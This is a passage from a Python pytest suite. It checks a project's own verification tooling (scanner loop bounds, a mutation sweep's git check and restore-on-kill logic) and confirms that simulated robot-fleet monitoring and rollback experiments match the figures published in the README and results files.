    monkeypatch.setattr(mod, "_skip_heredoc", _bounded_true())
    monkeypatch.setattr(mod, "_heredoc_jump", _jump_accepting_any_non_none)
    try:
        mod._without_hcl_comments(hcl)
    except (RuntimeError, AssertionError) as exc:
        # Two bounds, either of which is a pass, and they are not the same
        # bound. RuntimeError is `_resume_at` in the scanner itself, which is
        # the one that holds in PRODUCTION and when `_heredoc_jump` has been
        # replaced wholesale. AssertionError is the counting spy above, which
        # is what keeps THIS TEST bounded if `_resume_at` is ever removed.
        # Accepting either means neither can be deleted silently: with both
        # gone this block hangs.
        assert ("not an advancing index" in str(exc)
                or "not advancing" in str(exc)), (
            "the loop was stopped by something other than either bound: %s"
            % exc)
    else:
        raise AssertionError(
            "the blanker returned with a non-advancing _heredoc_jump in "
            "place, so neither the scanner's own guard nor the cap above "
            "fires -- this test would hang rather than fail if the real "
            "guard regressed")


def test_the_hcl_scanners_refuse_a_non_advancing_index_at_the_loop(monkeypatch):
    """The bound sits at the loops that trust `_heredoc_jump`.

    `_heredoc_jump` already refuses every non-advancing value, and
    `test_the_heredoc_scanners_only_advance_on_a_real_index` pins that. But a
    loop that takes its index from a function is only as bounded as that
    function: if the whole of `_heredoc_jump` is replaced with `return True`,
    no guard inside it survives, because there is no longer a `_heredoc_jump`,
    and both scanners spin on index 1.

    `_resume_at` puts the bound AT THE LOOP, where it holds whatever
    `_heredoc_jump` has become: with `_heredoc_jump` neutralized to `return
    True`, `scripts/check_infra_claims.py` raises a named RuntimeError at once
    instead of climbing to the cap.
    """
    mod = _infra_module()

    # Every value that is not an advancing index raises. `True` is the sharp
    # case; `bool` is a subclass of `int`, so an `isinstance` check here would
    # accept it at any index and a `> i` check alone would accept it at i ==
    # 0. The index matters and `i=5` alone hides the one case that bites.
    # `isinstance(True, int)` is True, so an isinstance weakening accepts
    # `True`, but ONLY where `True > i` holds, which is i == 0 and nowhere
    # else. Probing at i=5 refuses True under both spellings; i=0 is the probe
    # that separates them, and a heredoc at offset 0 is a real file.
    for bad, at in ((True, 0), (True, 5), (0, 0), (0, 5), (5, 5),
                    (-1, 5), ("5", 5), (4.9, 5), (None, 5), (1, 1)):
        try:
            mod._resume_at(bad, at, "test")
        except RuntimeError as exc:
            assert "not an advancing index" in str(exc), (
                "%r at index %d was refused by something other than the "
                "guard: %s" % (bad, at, exc))
        else:
            raise AssertionError(
                "%r was accepted as a place to resume scanning from %d, so "
                "the loop would spin on it. `type(end) is int` is what "
                "refuses True here; isinstance() would accept it at index 0."
                % (bad, at))

    # A real advance is returned unchanged, or the checker refuses its own
    # tree and the refusals above would be satisfied by a function that always
    # raises.
    assert mod._resume_at(9, 5, "test") == 9

    # Both scanners route through it. Asserting on `_resume_at` alone would
    # pass against a tree where neither loop called it. The neutralization is
    # `return True`, applied to the binding each scanner actually resolves.
    root = pathlib.Path(__file__).resolve().parent.parent
    hcl = (root / "terraform" / "variables.tf").read_text()
    assert "<<" in hcl, "variables.tf has no heredoc, so this proves nothing"
    # The stub counts its own calls, because this test removes the only thing
    # stopping these loops and must not become the hang it is testing for. If
    # `_resume_at` is ever mutated away, as the sweep does, the loops below
    # spin, and without this cap the sweep would hang and report nothing. The
    # test above carries the same cap for the same reason.
    openings = hcl.count("<<")

    def _capped_true(calls=[0], cap=openings * 4 + 16):
        def stub(text, i):
            calls[0] += 1
            if calls[0] > cap:
                raise AssertionError(
                    "the scanner probed _heredoc_jump %d times for a file "
                    "with %d heredoc openings: it is not advancing and "
                    "_resume_at is not stopping it" % (calls[0], openings))
            return True
        return stub

    for name, call in (("comment blanker",
                        lambda: mod._without_hcl_comments(hcl)),
                       ("brace counter",
                        lambda: mod._hcl_blocks(hcl, "variable"))):
        monkeypatch.setattr(mod, "_heredoc_jump", _capped_true())
        try:
            call()
        except RuntimeError as exc:
            assert name in str(exc), (
                "the %s raised, but not from its own guard: %s" % (name, exc))
        else:
            raise AssertionError(
                "the %s completed with _heredoc_jump neutralized to `return "
                "True`, so it is not bounded at the loop and would spin if "
                "the helper were ever replaced" % name)


def test_the_dirty_tree_refusal_runs_a_git_command_git_will_accept(tmp_path, monkeypatch):
    """The dirty-tree refusal runs a git command git will accept.

    `-c` is a GLOBAL git option and belongs before `status`: after it git
    answers `unknown switch 'c'` and exits 129, and `tree_is_clean` reading
    any non-zero exit as "not a git work tree" would return CLEAN, so the
    function could never return False while README.md says "It refuses to
    start if the tree is dirty" and SAMPLE_RUN.md says the capture is taken
    from a clean checkout because of it.

    This test captures the argument list rather than the output, because the
    risk is in the argv and not in the parsing.
    """
    mod = _sweep_module()

    class _Result:
        def __init__(self, out="", code=0, err=""):
            self.stdout, self.returncode, self.stderr = out, code, err

    class _Recorder:
        def __init__(self, result):
            self.result, self.argv = result, None

        def run(self, *a, **k):
            self.argv = a[0]
            return self.result

    rec = _Recorder(_Result(""))
    monkeypatch.setattr(mod, "subprocess", rec)
    mod.tree_is_clean()
    argv = rec.argv
    assert argv[0] == "git" and "status" in argv, argv
    # A global option before the subcommand. Written after it, git refuses
    # the whole invocation, which is not a parsing difference, it is the
    # command never running.
    for glob in ("-c", "-C"):
        assert glob in argv, argv
        assert argv.index(glob) < argv.index("status"), (
            "%s is a global git option and comes after the subcommand; "
            "git exits 129 on this and the refusal never runs: %r"
            % (glob, argv))

    # A failed git in a tree that has a .git must refuse, not pass.
    # This is the guard that catches a misplaced global option on the
    # first run: the check could not be performed, and answering "clean"
    # is how that goes unnoticed.
    #
    # Root is redirected and not asserted about. Asking whether this
    # checkout has a .git makes the test a claim about how the reader
    # obtained the repository: a zip download, or the clean copy the
    # shared checker makes to run the suite without a .env, has none, and
    # the assertion fails on a tree where nothing is wrong. Both branches
    # are exercised below against directories this test builds.
    with_git = tmp_path / "with-git"
    (with_git / ".git").mkdir(parents=True)
    monkeypatch.setattr(mod, "ROOT", with_git)
    monkeypatch.setattr(mod, "subprocess", _Recorder(_Result("", 129, "error: unknown switch `c'")))
    clean, detail = mod.tree_is_clean()
    assert not clean, (
        "a `git status` that FAILED was reported as a clean tree: %r"
        % detail)
    assert "129" in detail, detail

    # The other half, or the rule above would be "refuse whenever git
    # fails" and would break every tarball download. No .git is a fair
    # reason to skip: there is no history to read.
    without_git = tmp_path / "no-git"
    without_git.mkdir()
    monkeypatch.setattr(mod, "ROOT", without_git)
    clean, detail = mod.tree_is_clean()
    assert clean, (
        "a tree with no .git at all was refused rather than skipped: %r"
        % detail)


def test_the_sweep_leaves_the_file_back_and_the_sentinel_gone(tmp_path,
                                                             monkeypatch):
    """Both end states. This is not a test of the order.

    It inspects the world after `restore_target` returns, where both things
    have happened whichever came first, so it cannot see an order; its
    sibling `test_the_sweep_clears_the_sentinel_only_after_the_file_is_back`
    records the sequence through patched fakes and is the one that pins it.
    A name that claims more than the body checks is the thing this suite
    exists to refuse, so the name says what is checked.
    """
    mod = _sweep_module()
    target = tmp_path / "thing.py"
    target.write_text("MUTANT\n")
    sentinel = tmp_path / ".mutation-sweep-mutating"
    sentinel.write_text("{}")
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    monkeypatch.setattr(mod, "SENTINEL", sentinel)

    mod.restore_target(target, "ORIGINAL\n")
    assert target.read_text() == "ORIGINAL\n", "the file did not come back"
    assert not sentinel.exists(), "the sentinel outlived the restore"


def test_a_killed_sweep_is_undone_by_the_signal_handler_it_installs(tmp_path,
                                                                    monkeypatch):
    """SIGTERM and SIGHUP run no `finally`, and they ARE catchable.

    The handler is a factory rather than a closure precisely so this test can
    exist: as a closure inside run_one it could only be exercised by killing a
    real sweep mid-patch, and nothing would have pinned it.

    `signal.raise_signal` AND `signal.signal` are patched on the module the
    code resolves, not on a copy: the handler must re-raise, and a test that
    let it would die of SIGTERM instead of reporting.
    """
    mod = _sweep_module()
    target = tmp_path / "thing.py"
    target.write_text("MUTANT\n")
    sentinel = tmp_path / ".mutation-sweep-mutating"
    sentinel.write_text("{}")
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    monkeypatch.setattr(mod, "SENTINEL", sentinel)

    raised, defaulted = [], []
    monkeypatch.setattr(mod.signal, "raise_signal", raised.append)
    monkeypatch.setattr(mod.signal, "signal",
                        lambda num, how: defaulted.append((num, how)))

    handler = mod.restoring_signal_handler(target, "ORIGINAL\n")
    handler(signal.SIGTERM, None)

    assert target.read_text() == "ORIGINAL\n", (
        "a catchable signal left the mutant on disk")
    assert not sentinel.exists()
    # It dies of what killed it. A handler that restores and then returns
    # swallows the signal: the sweep would carry on after a `kill`, which is
    # not what the caller asked for and is not what the docstring claims.
    assert raised == [signal.SIGTERM], (
        "the signal was not re-raised, so this handler absorbs a stop: %r"
        % raised)
    assert (signal.SIGTERM, signal.SIG_DFL) in defaulted, (
        "the signal was re-raised without first restoring the default "
        "disposition, which re-enters this handler: %r" % defaulted)


def test_a_killed_sweep_names_its_patch_and_the_next_run_undoes_it(tmp_path,
                                                                   monkeypatch):
    """A killed sweep's patch is named on disk, and the next run undoes it.

    Python's default disposition for SIGTERM terminates the process
    immediately, no `finally`, no `atexit`, no `__exit__`, and SIGKILL cannot
    be caught at all. An interrupted sweep would therefore leave a mutation in
    a tracked shipped module with nothing on disk naming it, and the `sha(p)
    != before` check could not fire because the process that runs it is gone.
    A further modified file is easy to miss in a `git status` that already
    lists many.

    Run against a temporary tree. ROOT and SENTINEL are redirected, so no part
    of this test can write into the repository it is testing.
    """
    mod = _sweep_module()
    entry = mod.MUTATIONS[0]
    original = (pathlib.Path(__file__).resolve().parent.parent
                / entry["file"]).read_text()
    assert entry["find"] in original, (
        "the first entry no longer matches its target, so the repair below "
        "would be proving nothing")

    target = tmp_path / entry["file"]
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(original)
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    monkeypatch.setattr(mod, "SENTINEL", tmp_path / ".mutation-sweep-mutating")

    # Exactly what run_one does before it patches, and then the kill: no
    # restore, no `finally`, nothing.
    mod._record_mutation(entry, original)
    target.write_text(original.replace(entry["find"], entry["replace"], 1))
    assert target.read_text() != original, "the mutation did not apply"
    assert mod.SENTINEL.exists(), "nothing on disk names the patched file"
    assert entry["file"] in mod.SENTINEL.read_text()

    ok, detail = mod.repair_interrupted_sweep()
    assert ok, detail
    assert target.read_text() == original, (
        "the mutation was not undone: %s" % detail)
    assert not mod.SENTINEL.exists(), "the sentinel outlived the repair"

    # A repair that cannot be proven right must not be applied. With the
    # recorded hash wrong, reversing the replacement no longer reproduces the
    # pre-sweep file, and writing something plausible would be worse than
    # stopping.
    mod._record_mutation(entry, original)
    target.write_text(original.replace(entry["find"], entry["replace"], 1))
    mod.SENTINEL.write_text(mod.SENTINEL.read_text().replace(
        hashlib.sha256(original.encode()).hexdigest(), "0" * 64))
    mutated = target.read_text()
    ok, detail = mod.repair_interrupted_sweep()
    assert not ok, "a repair it cannot verify was applied anyway"
    assert target.read_text() == mutated, "the file was rewritten regardless"
    assert mod.SENTINEL.exists(), "a refusal must leave the evidence in place"


def test_m5_an_unregistered_version_reaching_the_fleet_is_read_from_the_rows(
        m5_result):
    """P3's verdict. A summary flag that agrees with no row is not a finding."""
    assert m5_result["summary"]["unregistered_version_can_reach_fleet"] is True
    assert any(p["reaches_fleet"] and "direct write" in p["path"]
               for p in m5_result["paths"])


def test_a_cell_that_could_not_be_measured_says_which_reason_it_was(
        monkeypatch):
    """`alerted: False` is a reading, and only one of three failures earns it.

    run() has three ways to produce no result: the monitor's baseline never
    formed, the monitor watched and never fired, or the fleet alerted and then
    never converged. Only the middle one is a silent cell, which is what
    `alerted: False` says; the first means nothing watched, and in the third
    an alert did fire. A reader cannot tell an unexamined cell from a silent
    one after the fact, so the reason travels with the row.
    """
    for reason, expected_alerted in ((m1.NO_ALERT, False),
                                     (m1.NO_BASELINE, None),
                                     (m1.NO_CONVERGE, None)):
        # severity_sweep resolves `run` through the module, so patching the
        # module attribute is patching the binding it calls.
        monkeypatch.setattr(m1, "run", lambda **kw: {"unmeasured": reason})
        rows = m1.severity_sweep(sizes=(2,), severities=(0.10,))
        assert len(rows) == 1
        row = rows[0]
        assert row["unmeasured"] == reason
        # `is` and not `==`: False == 0 and None is not False, and this row
        # exists to show which of the two it carries.
        assert row["alerted"] is expected_alerted, reason
        assert row["ratio"] is None and row["detect_dominates"] is None

        # The fleet-size sweep keeps such a row, because dropping it would
        # report a completer sweep than was run, the mistake
        # severity_sweep's own docstring argues against.
        swept = m1.sweep_fleet_sizes(sizes=(2, 4))
        assert len(swept) == 2, "an unmeasurable configuration was dropped"
        assert all(r["unmeasured"] == reason for r in swept)
        assert all(r["detect"] is None for r in swept)


def test_the_three_reasons_are_distinct_sentences():
    """Three reasons that read alike would defeat the row above."""
    reasons = [m1.NO_ALERT, m1.NO_BASELINE, m1.NO_CONVERGE]
    assert len(set(reasons)) == 3
    assert all(isinstance(r, str) and r for r in reasons)
    # The bound belongs in the sentence: "no alert fired" without it does not
    # say how long nothing fired for.
    assert str(m1.MAX_FRAMES) in m1.NO_ALERT


def test_the_poll_sweep_answers_to_the_intervals_it_is_handed():
    """A constant cannot follow its input, applied to the poll sweep.

    `run_all.py --check` compares the rebuilt file byte for byte, so a
    function returning a frozen copy of its own published rows passes it
    forever. The only thing that separates a measurement from a memo is
    handing it an input it has never been published with.
    """
    rows = m1.sweep_poll_intervals(polls=(240,), n_robots=4)
    assert [r["poll_every"] for r in rows] == [240], (
        "sweep_poll_intervals ignored the intervals it was handed: %r"
        % ([r.get("poll_every") for r in rows],))
    assert len(rows) == 1, rows


def test_the_decide_sweep_answers_to_the_constant_it_is_handed():
    """The decide sweep runs at the constant it is given, and the constant
    moves the cost: a sweep that replayed the policy value would publish
    one figure three times."""
    rows = m1.sweep_decide(decides=(30, 70))
    assert [r["decide_frames"] for r in rows] == [30, 70], rows
    assert rows[0]["fleet_frames_on_bad_model"] < rows[1]["fleet_frames_on_bad_model"], rows


def test_the_poll_sweeps_last_column_is_computed_from_its_own_row():
    """The ratio column is the finding, so it must not be a second measurement.

    `frames / (n_robots * poll_every)` is what makes "fleet size times poll
    interval" checkable, and a column computed from anything other than the
    row it sits in could agree with the prose while disagreeing with the
    frames beside it.
    """
    from scripts import check_readme_numbers as deriver
    published = json.loads(
        (pathlib.Path(__file__).resolve().parent.parent
         / "results" / "m1_rollback.json").read_text())
    rows = published["poll_interval_sweep"]
    assert rows, "the poll sweep published no rows"
    n = published["inputs"]["n_robots"]
    for r in rows:
        if r.get("unmeasured"):
            continue
        assert r["frames_per_robot_interval"] == deriver.frames_per_robot_interval(
            r["fleet_frames_on_bad_model"], n, r["poll_every"]), r
    # The sweep has to separate the three cases, or it is a column of
    # ones that says nothing: the README draws a conclusion from a row above
    # 1.0 and a row below it.
    ratios = [r["frames_per_robot_interval"] for r in rows
              if not r.get("unmeasured")]
    assert any(x > 1.0 for x in ratios) and any(x < 1.0 for x in ratios), (
        "every interval gives the same relation to N x poll (%r), so the "
        "sweep shows nothing the headline did not" % (ratios,))


def test_the_fleet_size_sweep_publishes_what_each_row_cost():
    """The fleet-size sweep publishes what each row COST, not only how LONG
    it took, because cost is the quantity the headline publishes."""
    from scripts import check_readme_numbers as deriver
    published = json.loads(
        (pathlib.Path(__file__).resolve().parent.parent
         / "results" / "m1_rollback.json").read_text())
    for name in ("fleet_size_sweep", "fleet_size_sweep_second_seed"):
        for r in published[name]:
            if r.get("unmeasured"):
                continue
            assert r["fleet_frames_on_bad_model"] is not None, (name, r)
            assert r["frames_per_robot_interval"] == \
                deriver.frames_per_robot_interval(
                    r["fleet_frames_on_bad_model"], r["n_robots"],
                    published["inputs"]["poll_every"]), r
    headline = [r for r in published["fleet_size_sweep"]
                if r["n_robots"] == published["inputs"]["n_robots"]]
    assert headline, "the sweep does not contain the headline fleet size"
    assert (headline[0]["fleet_frames_on_bad_model"]
            == published["fleet_frames_on_bad_model"]), (
        "the sweep row for the headline fleet size disagrees with the "
        "headline's own frame count")


def test_m4_each_bit_identical_rebuild_has_raw_floats_equal_to_the_original():
    """At the shipped seeds each rebuild M4 reports bit-identical gives the
    original weights float for float, not only the same 12-place hash."""
    from experiments import m4_reproducibility as m4
    for frac in (0.0, 0.40):
        weights, rec, _, rows_used = common.build(frac)
        assert trainer_model.train(rows_used, rec["config"]) == weights, frac
        assert m4._train_from(m4._recipe(frac), rec["config"]) == weights, frac
    weights, rec, _, _ = common.build(0.0)
    from generator import scenes
    assert trainer_model.train(scenes.dataset(common.TRAIN_SEED), rec["config"]) == weights


def test_drift_zero_is_the_original_code_path_and_not_an_equivalent_one():
    """A drift parameter must not put float arithmetic between seed and bytes.

    "The same seed reproduces the same dataset bytes" is a published claim
    with a test and a sweep entry behind it. A drift parameter that recomputed
    the class mix on every frame, even to the same values, would make that
    claim depend on floating-point reproducibility rather than on the RNG. The
    generator branches on `person_drift` being falsy for that reason, and this
    is what says so.
    """
    from generator import scenes
    plain = scenes.episode(11, n_frames=25)
    explicit_zero = scenes.episode(11, n_frames=25, person_drift=0.0)
    assert plain == explicit_zero, (
        "drift=0.0 no longer reproduces the default episode byte for byte")
    drifted = scenes.episode(11, n_frames=25, person_drift=0.5)
    assert drifted != plain, (
        "a drift of 0.5 produced the same episode as no drift at all, so the "
        "parameter is not reaching the draw")


def test_the_drifted_mix_is_still_a_distribution(monkeypatch):
    """`_pick_class` walks a cumulative sum and raises if the value falls past
    every class, so a mix that does not total 1.0 is a crash or a silent
    reweighting. The static mix is checked at import; the drifted one is
    computed per frame and is checked here, with the other two classes
    keeping their static ratio to each other."""
    from generator import scenes
    for drift in (-0.9, -0.5, 0.0, 0.5, 2.0):
        for t_ in (0.0, 0.25, 0.5, 1.0):
            mix = scenes.drifted_mix(drift, t_)
            total = sum(w for _, w in mix)
            assert abs(total - 1.0) < 1e-9, (drift, t_, mix, total)
            assert all(w >= 0.0 for _, w in mix), (drift, t_, mix)
            got, static = dict(mix), dict(scenes.CLASS_MIX)
            assert abs(got[scenes.PALLET] * static[scenes.FORKLIFT]
                       - got[scenes.FORKLIFT] * static[scenes.PALLET]) < 1e-12, (drift, t_, mix)
    # An episode draws frame i at t = i / (n_frames - 1): 0.0 first, 1.0 last.
    seen, real = [], scenes.drifted_mix

    def recorded(drift, t_):
        seen.append(t_)
        return real(drift, t_)
    monkeypatch.setattr(scenes, "drifted_mix", recorded)
    scenes.episode(11, n_frames=5, person_drift=0.5)
    monkeypatch.undo()
    assert seen == [0.0, 0.25, 0.5, 0.75, 1.0], seen
    # It moves the class it names, in the direction it names.
    up = dict(scenes.drifted_mix(0.5, 1.0))[scenes.PERSON]
    down = dict(scenes.drifted_mix(-0.5, 1.0))[scenes.PERSON]
    base = dict(scenes.CLASS_MIX)[scenes.PERSON]
    assert down < base < up, (down, base, up)


def test_a_draw_past_a_mix_short_only_by_rounding_falls_in_the_last_class():
    """A drifted mix can sum to a hair under 1.0, and a draw above that sum
    takes the last class; a mix that leaves a real share out still raises."""
    from generator import scenes

    class Highest:
        def random(self):
            return 1.0 - 2 ** -53

    rounded = [("a", 0.5), ("b", 0.49999999999999977796)]
    assert sum(w for _, w in rounded) < Highest().random()
    assert scenes._pick_class(Highest(), rounded) == "b"
    with pytest.raises(ValueError, match="fell past every class"):
        scenes._pick_class(Highest(), [("a", 0.5), ("b", 0.4)])
    with pytest.raises(ValueError, match="fell past every class"):
        scenes._pick_class(Highest(), [("a", 0.5), ("b", 0.499999)])


def test_the_drift_sweep_runs_the_direction_that_can_false_alarm():
    """The sweep has to point at the alert condition or it measures nothing.

    `RateMonitor` fires when the person rate falls below mean minus k sigma.
    A fleet whose person rate rises moves away from that and cannot
    false-alarm however far it goes. A sweep over non-negative drifts alone
    therefore reads zero at every magnitude, and zero read that way says
    nothing about how well the baseline holds in a moving world. It says the
    sweep was pointed away from the one direction that can move it.
    """
    from experiments import m2_monitoring as m2
    assert any(d < 0 for d in m2.DRIFTS), (
        "every drift in the sweep is non-negative, so it is pointed away from "
        "the only direction that can produce a false alarm: %r" % (m2.DRIFTS,))
    assert 0.0 in m2.DRIFTS, (
        "the sweep no longer includes the stationary fleet every other M2 "
        "figure is measured on, so it has nothing to compare against")


def test_the_published_drift_column_still_separates_the_two_directions():
    """The README's conclusion is that the published zero depends on
    stationarity. That is a claim about the SHAPE of this column, so it is
    read back from the file rather than from the prose."""
    published = json.loads(
        (pathlib.Path(__file__).resolve().parent.parent
         / "results" / "m2_monitoring.json").read_text())
    rows = {r["person_drift"]: r for r in published["drift"]}
    assert 0.0 in rows, "the drift column has no stationary row"
    assert rows[0.0]["null_alerts"] == 0, (
        "the stationary row of the drift column disagrees with the headline "
        "false-alarm count")
    falling = [r for d, r in rows.items() if d < 0]
    assert falling, "the published column has no falling-rate row"
    assert any(r["null_alerts"] > 0 for r in falling), (
        "no falling-rate drift produced a single false alarm, so the README's "
        "conclusion that the published zero depends on stationarity is not "
        "what this column shows")


def test_the_sensitivity_sweep_answers_to_the_thresholds_it_is_handed():
    """The sensitivity sweep follows its input, as the poll sweep does."""
    rows = m2.sensitivity_sweep(ks=(3.0,))
    assert [r["k_sigma"] for r in rows] == [3.0], (
        "sensitivity_sweep ignored the thresholds it was handed: %r"
        % ([r.get("k_sigma") for r in rows],))


def test_a_dominating_threshold_is_one_that_wins_on_both_columns():
    """The claim the M2 sensitivity table makes is DOMINANCE, not "better".

    A threshold that catches more and false-alarms more is a trade and needs a
    judgment; one that catches more at no extra false alarm needs none. The
    helper is handed rows where the answer is known, including the case where
    the published threshold is already on the frontier, because a function
    that always returns a name would read exactly like a finding.
    """
    base = {"k_sigma": 3.0, "light_alerts": 26, "null_alerts": 0}
    better = {"k_sigma": 2.5, "light_alerts": 36, "null_alerts": 0}
    trade = {"k_sigma": 2.0, "light_alerts": 41, "null_alerts": 3}
    worse = {"k_sigma": 4.0, "light_alerts": 15, "null_alerts": 0}
    assert m2.dominating_thresholds([base, better, trade, worse]) == [2.5]
    assert m2.dominating_thresholds([base, trade, worse]) == [], (
        "a threshold that buys catches with false alarms is a trade, not a "
        "dominator")
    assert m2.dominating_thresholds([better, trade], published_k=3.0) == [], (
        "with no published row to compare against there is nothing to "
        "dominate")


def test_the_published_dominating_threshold_is_the_one_the_readme_names():
    """The README says k = 2.5 strictly dominates the published 3.0. That is a
    claim about a measurement, so it is read back from the file."""
    published = json.loads(
        (pathlib.Path(__file__).resolve().parent.parent
         / "results" / "m2_monitoring.json").read_text())
    readme = (pathlib.Path(__file__).resolve().parent.parent
              / "README.md").read_text()
    dominating = published["thresholds_dominating_the_published_one"]
    if dominating:
        for k in dominating:
            assert ("k = %s STRICTLY DOMINATES" % k) in readme, (
                "results/ says k=%s dominates the published threshold and the "
                "README does not say so" % k)
    else:
        assert "STRICTLY DOMINATES" not in readme, (
            "the README claims a dominating threshold and results/ finds none")


def test_the_reseed_and_oracle_rows_record_what_they_watched():
    """Both sentences the README draws from these rows, "at the same light
    regression", "both come from the same trials", are carried by the rows
    themselves, so a gate can read them."""
    published = json.loads(
        (pathlib.Path(__file__).resolve().parent.parent
         / "results" / "m2_monitoring.json").read_text())
    light_cells = {r["corrupt_fraction"] for r in published["rows"]
                   if r["corrupt_fraction"] == m2.LIGHT_FRACTION}
    assert light_cells, "the grid has no light-regression cell to agree with"
    for r in published["reseeds"]:
        assert r["corrupt_fraction"] == m2.LIGHT_FRACTION, (
            "a reseed row watched %r and the light table publishes %r"
            % (r["corrupt_fraction"], m2.LIGHT_FRACTION))
        assert r["seed_stride"] == m2.SEED_STRIDE, r
    deployable = {(r["corrupt_fraction"], r["n_robots"]): r
                  for r in published["rows"]}
    for r in published["oracle_rows"]:
        twin = deployable[(r["corrupt_fraction"], r["n_robots"])]
        assert r["candidate_sha"] == twin["candidate_sha"], (
            "the oracle row for fraction %s at %d robots watched a DIFFERENT "
            "model from the deployable row beside it, so the gap between the "
            "two columns is not the value of the labels"
            % (r["corrupt_fraction"], r["n_robots"]))
        assert r["k_sigma"] == published["k_sigma"], r


def test_the_blank_cell_sweep_answers_to_its_seeds_and_is_not_a_frozen_copy():
    """The test below reads results/ and cannot tell measured from asserted.

    `test_the_blank_cell_seeds_are_measured_and_not_asserted` loads
    results/m1_rollback.json from disk and checks the shape of the published
    rows. It never calls `blank_cells_across_seeds`. So the sentence it is named
    for (the README's "the blanks are the draw and not the size", a claim that
    three seeds were re-measured) is satisfied by a function that returns a
    frozen copy of last run's answer, forever. Nor does `run_all.py --check` see
    it. That gate rebuilds results/ and compares bytes; a function returning the
    shipped rows verbatim rebuilds them exactly.

    A constant cannot follow its input, and that difference is the
    discriminator. This calls the live function with a seed list it has never
    been published with and requires the answer to be about those seeds. One
    seed and one fleet size, because the test is about the plumbing and not
    the physics, and it takes about four seconds.
    """
    rows = m1.blank_cells_across_seeds(seeds=(4321,), sizes=(2,))
    assert [r["fleet_seed"] for r in rows] == [4321], (
        "blank_cells_across_seeds ignored the seeds it was handed and "
        "returned %r -- a frozen copy of another run answers this way"
        % ([r.get("fleet_seed") for r in rows],))
    assert [r["n_robots"] for r in rows] == [2], rows
    assert len(rows) == 1, (
        "one seed and one fleet size must give exactly one row, not %d"
        % len(rows))
    # The row must also be a measurement and not only a shape with the fields
    # filled in: a cell either alerted, or says in its own words why it could
    # not be read.
    assert rows[0]["alerted"] in (True, False, None)
    assert (rows[0]["unmeasured"] is None) == (rows[0]["detect"] is not None)


def test_the_blank_cell_seeds_are_measured_and_not_asserted():
    """The README's "the blanks are the draw and not the size" needs other
    seeds.

    That sentence names three fleet seeds and an outcome. The measurement
    is held in results/ and read back here, so a change that moves those
    cells cannot leave the sentence standing.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    published = json.loads(
        (root / "results" / "m1_rollback.json").read_text())
    across = published["severity_blank_cells_across_seeds"]
    seeds = []
    for r in across:
        if r["fleet_seed"] not in seeds:
            seeds.append(r["fleet_seed"])
    assert seeds == list(m1.BLANK_CELL_SEEDS)
    assert {r["n_robots"] for r in across} == {2, 4}
    assert {r["corrupt_fraction"] for r in across} == {min(m1.SEVERITIES)}
    assert len(across) == len(seeds) * 2

    blank = [s for s in seeds
             if not any(r["alerted"] for r in across if r["fleet_seed"] == s)]
    alerting = [s for s in seeds
                if all(r["alerted"] for r in across if r["fleet_seed"] == s)]
    # The sentence the README draws, asserted as a shape rather than as the
    # three numbers it happens to have: SOME seed blanks both cells and SOME
    # OTHER seed alerts on both, which is what makes the blanks a property of
    # the draw. A run where every seed agreed would say nothing at all.
    assert blank and alerting, (
        "every seed agrees, so this block no longer shows the blanks are the "
        "draw and the README sentence has lost its evidence")
    assert set(blank) | set(alerting) == set(seeds)
    for r in across:
        if r["alerted"]:
            assert isinstance(r["detect"], int) and r["unmeasured"] is None
        else:
            assert r["detect"] is None and r["unmeasured"]


def test_the_multiplier_word_refuses_a_number_it_has_no_spelling_for():
    """`multiplier` refuses a number it has no spelling for.

    It exists because a claim can be carried in a word, "recall moved about
    eight times further than accuracy", "at twice that size", where the
    deriver anchors digits and therefore sees nothing. A lookup that
    silently returned None for a number it has no word for would put `None`
    in an anchor and report the figure as unanchored, which reads as a prose
    error and not as a table that needs a row.
    """
    mod = _deriver()
    # The spellings it does have are the ones the prose uses.
    assert mod.multiplier(2) == "twice"
    assert mod.multiplier(8) == "eight times"
    for n, w in mod.MULTIPLIER_WORDS.items():
        assert mod.multiplier(n) == w
        assert isinstance(w, str) and w
    # A number it does not have is a legible refusal, not a None.
    missing = max(mod.MULTIPLIER_WORDS) + 1
    assert missing not in mod.MULTIPLIER_WORDS
    # `match=` and not a bare `raises`. A test that requires a failure and
    # says nothing about which one stays green on any other SystemExit,
    # including one raised for an unrelated reason three frames away. The
    # message is part of what is being pinned, because the message is what a
    # reader of a red run gets.
    with pytest.raises(SystemExit, match="no multiplier word for") as exit_info:
        mod.multiplier(missing)
    said = str(exit_info.value)
    assert "multiplier word" in said and repr(missing) in said
    # A refusal that returned a value instead would be invisible here: assert
    # the thing a no-op version could not do, which is raise.
    assert not isinstance(exit_info.value.code, int) or exit_info.value.code


def test_two_figures_may_not_guard_the_same_words():
    """`overlapping_anchors` is the rule that catches a figure repointed at a
    sentence another figure already holds.

    The exactly-once rule is per figure, so moving figure B's anchor onto
    figure A's sentence satisfies it twice over while B's old sentence is left
    guarded by nothing and free to say anything. The count stays right, the
    labels stay unique, and every anchor still matches exactly once, so
    nothing else notices.
    """
    mod = _deriver()
    root = pathlib.Path(__file__).resolve().parent.parent
    text = re.sub(r"\s+", " ", (root / "README.md").read_text())

    # The shipped tree is the control, and it must report
    # nothing.
    assert mod.overlapping_anchors(text) == []

    # Now build the collision, from the deriver's own figures rather than
    # from a hand-written pair, so this cannot drift from what it checks.
    figs = mod.figures()
    assert len(figs) > 1, "one figure cannot collide with another"
    (label_a, value_a, anchor_a) = figs[0]
    victim = None
    for label_b, value_b, anchor_b in figs[1:]:
        if str(value_b) != str(value_a):
            victim = (label_b, value_b, anchor_b)
            break
    assert victim, "every figure carries the same value, so no collision is possible"

    def two_figures_on_one_sentence():
        return [figs[0], (victim[0], value_a, anchor_a)]

    mod.figures = two_figures_on_one_sentence
    problems = mod.overlapping_anchors(text)
    assert problems, (
        "two figures were pointed at the same words and the check was quiet")
    assert any(label_a in p and victim[0] in p for p in problems), problems


def test_m6_reports_how_many_trials_its_cost_medians_leave_out():
    """A trial with no frame count is counted, not silently dropped.

    The two cost medians can only use trials that have a complete cost. A
    trial whose fleet monitor never alerted has none, and the summary states
    how many such trials the medians leave out.
    """
    from experiments import m6_canary
    rows = [{"canary_size": 1, "corrupt_fraction": 0.10, "measured": 3,
             "caught_in_canary": 0, "frames_by_seed": [3000, None, 5000]},
            {"canary_size": 2, "corrupt_fraction": 0.10, "measured": 3,
